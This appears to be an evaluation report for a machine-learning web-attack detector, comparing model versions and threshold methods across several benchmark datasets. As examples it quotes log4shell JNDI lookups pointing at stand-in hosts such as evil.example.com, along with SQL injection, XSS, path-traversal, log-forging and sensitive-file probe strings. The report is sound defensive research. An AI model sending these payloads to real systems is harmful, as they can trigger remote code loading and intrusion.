| B3 split | **−0.93 (−1.35 to −0.71) 5/5** | −0.83 (−1.60 to +0.00) 4/5 | **−7.97 (−12.41 to −2.83) 5/5** | −5.70 (−7.41 to −3.11) 5/5 | −0.10 (−0.15 to −0.03) 5/5 | +1.43 (−0.02 to +3.22) 4/5 | −0.05 (−0.19 to +0.12) 3/5 | −0.01 (−0.02 to +0.00) 4/5 | −12.92 (−22.89 to −7.61) 5/5 |
| `b1-both` seed spread | 0.67 | 2.15 | 2.24 | 7.49 | 0.12 | 9.88 | 1.16 | 0.03 | 22.82 |

AUC and the ranking at 1% false alarms on the set, option C:

| Variant | Validation AUC | ModSec-WP AUC | ECML AUC | CSIC AUC | ModSec-WP det. at 1% | ECML det. at 1% |
|---|---|---|---|---|---|---|
| B2 | **−0.0007 5/5** | **−0.0111 5/5** | **−0.0316 5/5** | **−0.0244 5/5** | **−12.23 5/5** | **−4.93 5/5** |
| B3 window | −0.0002 5/5 | +0.0002 3/5 | +0.0013 5/5 | 0.0000 | +0.35 5/5 | +0.60 5/5 |
| B3 split | −0.0001 5/5 | +0.0005 4/5 | +0.0015 5/5 | 0.0000 | +0.39 5/5 | +1.29 5/5 |
| `b1-both` seed spread | 0.0005 | 0.0026 | 0.0174 | 0.0174 | 4.55 | 4.37 |

With the method request, no B3 effect is clear on any set, and B2 has the same clear false-alarm
rises (ECML +34.5, SR-BH X-WAD +4.6). B2 on the `seeds-v3` models (`b2-vs-v3`) gives the same
picture: ECML false alarms 11.1% → 92.0% (+80.8, clear), SR-BH X-WAD +5.6 (clear), ModSec-WP
+3.1 (clear), and lower AUC on all test sets.

### What B2 shows

We looked at the test-set errors for this analysis (the top fields of the B2 false alarms of
seed 2026 on 8,000 normal requests of ECML, CSIC and SR-BH). No choice used a test set.

1. **The header threshold falls far below the one threshold.** Option C, distinct: header
   −1.82 to 0.59 over the seeds; the one threshold 0.90 to 3.16; query, cookie and body-json
   0.46 to 3.63. The normal validation headers have few distinct values (5,992 in 15,000
   requests), and the model scores them low. So the share of the header values above the
   threshold is reached at a very low score.
2. **So every header value that validation does not have becomes an alarm.** In seed 2026,
   the header is the top field of 6,806 of the 7,400 ECML false alarms (mostly
   `Cookie2: $Version="0"` to `"9"`, also `"1"`, which the B1 header values have), and of all
   8,000 CSIC false alarms (all 8,000 have the same old Konqueror User-Agent). ECML false alarms
   go from 10.9% to 73.7%, CSIC from 0.02% to 80% (100% in 4 seeds), SR-BH X-WAD from 0.3% to
   8.6%. The detection rises only because almost everything is an alarm.
3. **The ranking becomes worse.** The AUC falls on all sets (clear on validation, ModSec-WP,
   ECML and CSIC), and the detection at 1% false alarms on the set falls on ModSec-WP (−12.2)
   and SR-BH (−12.4), clear.
4. **Validation shows the problem only a little:** +0.68 points of false alarms (5/5, not
   clear), because a header value above its threshold is in many requests.

Verdict: **do not take B2.** A threshold for each location needs normal validation data that
shows the variety of each location. Our validation data has this for query, cookie and body
values, not for headers.

### What B3 shows

1. **B3 does not fix ATRDF log4shell** (0.7% → 0.3% window, 0.6% split; not measurable). The
   plan expected that the payload alone scores high. This is true for a short payload, but not
   for the ATRDF payloads. These have a long web address inside the expression, for example
   `${jndi:ldaphttps://<site>/uploads/<hash>.exe}`, and the model scores normal web
   addresses low. Over 400 ATRDF payloads, the median score of the expression alone is −2.5 to
   0.0 (per seed), below all thresholds; the split part gives the same scores. A short
   `${jndi:ldap://evil.example.com/a}` scores 2.4–5.1. The training set has only 98 log4shell
   rows, mostly with `fake.domain` and 4 with `http`. The B1 fixes probably also lowered the
   log4shell scores (the `http://` URLs make web addresses look normal): the same short payload scored 5.5–6.7 with the `seeds-v3` models (0.4–3.5
   points more, mean 2.2).
2. **With the method distinct, the parts raise the thresholds** (option C, seed 2026: 1.34 →
   2.62 window, 2.45 split): parts of long normal values (cookies, JSON bodies) score higher
   than the whole values. So detection falls on all sets: validation −1.2 / −0.9 (clear),
   ModSec-WP −9.2 / −8.0 (clear), ECML −5.5 / −4.5. False alarms also fall (ECML −6.1 / −5.7,
   not measurable).
3. **At the same validation false-alarm rate (method request), nothing changes measurably.**
   The ranking at 1% false alarms on the set rises a little on ModSec-WP, ECML and SR-BH (ECML
   +0.6 / +1.3, SR-BH +1.1 / +1.4), always inside the seed spread.
4. **Window or split, chosen on validation: split.** It loses less validation detection with
   the method distinct (−0.93 against −1.19) and has the same results with the method request.
   The difference between the two is small.
5. **Cost:** the parts add 60–65% more scored entries on validation (each method), and the
   scoring of ATRDF took about three times as long (217 s → 629 s, both methods together, with
   864 million characters in the distinct values).

Verdict: **do not take B3 now.** It does not fix the problem it was for, and with the v3
threshold method it costs detection. The log4shell problem is in the training data (step B4).

## v3 findings

1. **`http://` is the problem, not URLs.** 383 of 400 sampled SR-BH false alarms (X-WAD
   labels) are still the cookie `comment_author_url_<hash>=http://www.example.com` (3.95).
   `https://www.example.com/` gets −1.48. Today's traffic uses `https://`; open-redirect and
   file-inclusion payloads often use `http://`.
2. **A long normal part hides a short payload.** The ATRDF log4shell values look like
   `document${jndi:ldaphttps://<host>/uploads/<hash>.exe}` in `Sec-Fetch-Dest`. The payload
   alone (`${jndi:ldap://evil.com/a}`) gets 4.55 (v2 1.84), but the ATRDF value gets −3.42: the
   many n-grams of the URL look normal, and the row is scaled to length 1, so the few `${jndi:`
   n-grams count little. Option C finds 1.7% of the ATRDF log4shell requests.
3. **ECML false alarms rose to 11.8%** (option C), because the thresholds are lower. Most come
   from synthetic ECML headers: `Cookie2: $Version="2"` (97 of 400 sampled false
   alarms; 2.62, v2 0.96) and `Pragma` or `Cache-Control` values with quotes, such as `6='u'`.
   ECML normal values are random strings (finding 9 of v2).
4. **The ATRDF pickle cookies stay invisible** (change 8).
5. **The path rule matches random ECML paths.** Its `db-dump` pattern matched 908 normal and
   383 attack ECML requests (2.6% false alarms). On SR-BH it matched 356 requests with the
   normal label (backup files, `.git`, config backups). Some of them may be scanner requests
   that kept the normal label (finding 3 of v2).

## Problems during the v3 run

- **Out of memory.** The first v3 training (4 December, 02:28) stopped responding after pass 1.
  The 4 worker processes started with "fork" after the data was loaded. Python touches its
  objects, so each worker slowly made its own copy of the main process memory (1.5–2.6 GB
  each). RAM (7.9 GB) and swap (2 GB) became full. The machine swapped for 11 hours, until the
  kernel killed the training.
- **Fix.** `ParallelTransform` now starts its workers with "forkserver", so a worker does not
  copy the caller. The results do not change. Long steps run with a memory limit (see the
  README).
- **base64 tokens in a random order.** `base64_text` took the 3 longest base64 tokens of a value
  from a Python set. Strings of the same length have no fixed order in a set (the hash of a
  string changes in each process), so two builds gave different fields (37,957 against 37,943
  decoded fields). Now equal lengths are sorted as text, and a test checks it. The training set
  and the model were made again after the fix.
- **Time and memory** (memory limit 6.2 GB): building the training set 9.5 minutes, 6.2 GB;
  training 22 minutes, 6.2 GB of RAM and 1.3 GB of swap; evaluation 7 minutes, 2.3 GB.

## v2 summary (option B)

| Test set | Detection | False alarms | AUC | At 1% on the set |
|---|---|---|---|---|
| Injected test (81 open-appsec sites) | 98.5% | 0.25% | 0.999 | – |
| ModSec-WP | 80.3% | 0.09% | 0.981 | 84.4% |
| ECML/PKDD 2007 | 87.7% | 6.8% | 0.940 | 68.1% |
| SR-BH 2020, X-WAD labels | 72.6% | 3.9% | 0.873 | 39.1% |
| SR-BH 2020, original labels | 74.2% | 19.1% | 0.820 | 12.1% |
| ATRDF | 34.2% | 0.01% | 0.747 | 34.6% |
| CSIC 2010 | 19.1% | 0.02% | 0.606 | 21.2% |
| ModSecurity logs (attacks only, body logged) | 14.9% | – | – | – |

For comparison, the TUNA baseline gave 18.5% on CSIC (AUC 0.61) and 56.2% on ECML (AUC 0.93),
both at 1% on the set.

## v1 against v2

Option B. The changes from v1 to v2 are in the [model plan](model-plan.md#versions).

| Test set | v1 detection | v1 false alarms | v1 AUC | v2 detection | v2 false alarms | v2 AUC |
|---|---|---|---|---|---|---|
| Injected test | 90.6% | 0.87% | 0.992 | 98.5% | 0.25% | 0.999 |
| ModSec-WP | 74.2% | 0.05% | 0.975 | 80.3% | 0.09% | 0.981 |
| ECML/PKDD 2007 | 65.2% | 3.6% | 0.885 | 87.7% | 6.8% | 0.940 |
| SR-BH 2020, X-WAD | 8.9% | 0.1% | 0.281 | 72.6% | 3.9% | 0.873 |
| ATRDF | 26.6% | 0% | 0.703 | 34.2% | 0.01% | 0.747 |
| CSIC 2010 | 8.5% | 0% | 0.602 | 19.1% | 0.02% | 0.606 |
| ModSecurity logs | 5.0% | – | – | 14.9% | – | – |

The thresholds: v1 4.26 (A and B); v2 1.94 (A and B) and 2.99 (C).

## Header options (v2)

| Test set | A detection / false alarms | B detection / false alarms | C detection / false alarms |
|---|---|---|---|
| Injected test | 96.8% / 0.25% | 98.5% / 0.25% | 96.5% / 0.09% |
| ECML/PKDD 2007 | 87.7% / 6.6% | 87.7% / 6.8% | 85.5% / 3.6% |
| SR-BH 2020, X-WAD | 72.5% / 3.9% | 72.6% / 3.9% | 33.2% / 0.17% |
| ATRDF | 34.2% / 0% | 34.2% / 0.01% | 32.7% / 0% |
| ModSecurity logs | 14.9% | 14.9% | 8.3% |

Option C is worse now, for a reason that can be fixed (finding 4 below).

## Per attack type (v2, option B)

| Test set | Good | Weak |
|---|---|---|
| SR-BH (X-WAD) | path-traversal 93.7%, cmdi 91.0%, sqli 89.1%, crlf 82.3% | other 15.5%; X-WAD rows 67.4% |
| ECML/PKDD | xss 95.5%, xpathi 95.1%, ldapi 94.7%, ssi 87.1%, path-traversal 86.0%, sqli 84.9% | cmdi 72.4% |
| ModSec-WP | sqli 95.4%, path-traversal 95.8%, xss 82.9% | cmdi 31.9%, other 0% |
| ATRDF | path-traversal 100% | sqli 50.3%, xss 50.0%, cmdi 46.9%, log4shell 0%, crlf 0%, other 0% |
| ModSecurity logs | sqli 89.1%, path-traversal 74.5%, xss 72.7% | cmdi 24.3%, other (file probes) 9.2% |

## Findings (v2)

1. **Short values caused false alarms in v1.** The value `/` (cookie `_landing_page=/`) and
   `=` got high scores. v2 does not score values with fewer than 3 characters, the same rule
   as for the attack values.
2. **`+` in the path hid SQL injection.** The splitter does not form-decode the path, so SR-BH
   attacks such as `/blog/index.php/registration%29+UNION+ALL+select+NULL+--+` reached the
   model as `+union+all+select+`. v2 changes `+` to a space. SR-BH sqli went from about 5% to
   89%.
3. **Many SR-BH "normal" rows are attacks.** Normal paths with false alarms contain
   `<script>alert(1)`, `/etc/passwd` and `..%2F..%2F`. With the X-WAD labels, the false
   alarms go from 19.1% to 3.9%. Use the X-WAD result as the SR-BH result.
4. **One common value can set the threshold.** The threshold is the score of the request at
   the 99th percentile. When one value is in many requests, its score becomes the threshold:
   - Option C: the header `Accept: */*` gets 2.99, because `/*` and `*/` look like SQL
     comments. It is in almost every request.
   - Options A and B: one consent cookie (`eupubconsent-v2`) of one validation site, in 151
     requests, gets 1.94. This threshold is too low for other sites.
5. **URLs in values look like attacks.** In SR-BH, the WordPress cookie
   `comment_author_url_<hash>=http://www.example.com` gets 2.33, above the threshold of 1.94.
   It causes 15,043 of the SR-BH false alarms. Open-redirect and file-inclusion payloads are
   URLs, and the model learned that a URL is suspect.
6. **ATRDF has attacks that this design cannot see:**
   - Cookie injection (13,954 "other"): the payload is a Python pickle in base64
     (`gASV...`). The model sees only base64 text.
   - log4shell (6,862): the payload `${jndi:...}` is in `Sec-Fetch-Dest`,
     `Sec-Fetch-Site` and `Accept-Encoding`. Options A and B do not score these headers, and
     option C has a high threshold (finding 4).
   - Log forging (crlf, 7,142): `val=8567%0ASIGNOUT: user Esther`. A new line and normal
     words, with no attack signs.
7. **The ModSecurity logs are mostly file probes.** 50,613 of the attacks are requests for
   files such as `/.env` and `/.git/config`. They contain no payload. A value model cannot find
   them; a list of sensitive paths can.
8. **CSIC stays low (AUC 0.61).** Many CSIC "attacks" are bad values with no attack text, for
   example a letter in a postal code. This is the same result as TUNA. Only a model that knows
   the normal values of each parameter can find them (see the `CSIC2010` branch idea).
9. **ECML has 6.8% false alarms.** ECML normal values are random synthetic strings, which do
   not look like real traffic.
10. **The injection controls passed.** Swap requests got 0.6% false alarms and untouched
    requests 0.45% (option B, validation). So the model did not learn the injection itself.

## The v3 candidates of v2

| # | Change | For v2 finding | Status |
|---|---|---|---|
| 1 | Set the threshold so that one value cannot set it | 4 | Done in v3 (distinct threshold) |
| 2 | More weight for common normal values, more passes, a tuned `alpha` (on validation only) | 4, 5 | Done in v3 (grid) |
| 3 | Normal URL values in training | 5 | Done in v3, no effect: the problem is `http://` (v3 finding 1) |
| 4 | Decode base64 values and score the decoded text too | 6 | Done in v3, no gain: no deserialization payloads in training |
| 5 | A rule list for sensitive paths, reported apart from the model | 7 | Done in v3 |
| 6 | A stronger model | all | Not done |

## Open problems after v3

| Problem | Where | Measured |
|---|---|---|
| False alarms on random synthetic values and headers | ECML | 11.8% (option C). After step B1 (header values), no seed has the `Cookie2: $Version` false alarms (v3: 3 of 5 seeds; both fixes: 2 of 5), but the rate did not fall measurably |
| `http://` URL values look like attacks | SR-BH | 383 of 400 sampled false alarms. Fixed in [step B1](#step-b1-http-urls-and-standard-header-values): SR-BH X-WAD false alarms 3.90% → 0.31%; about half of the v3 SR-BH detection came from this cookie |
| A short payload inside a long normal value | ATRDF log4shell | 1.7% found |
| No deserialization payloads in training | ATRDF cookies ("other") | 0% found |
| The decoding-pass feature does not mark double encoding as suspect | Validation | `%2F` cookie false alarms |
| The path rule pattern `db-dump` matches random paths | ECML | 2.6% false alarms |
| Bad values with no attack text | CSIC | AUC 0.610 |
| Test results change between training runs | All test sets | ModSec-WP 82.5% or 91.9%. 5 seeds of v3: ModSecurity logs 17.1–31.1%, ATRDF 34.3–37.7% (see [seed runs](#seed-runs)) |
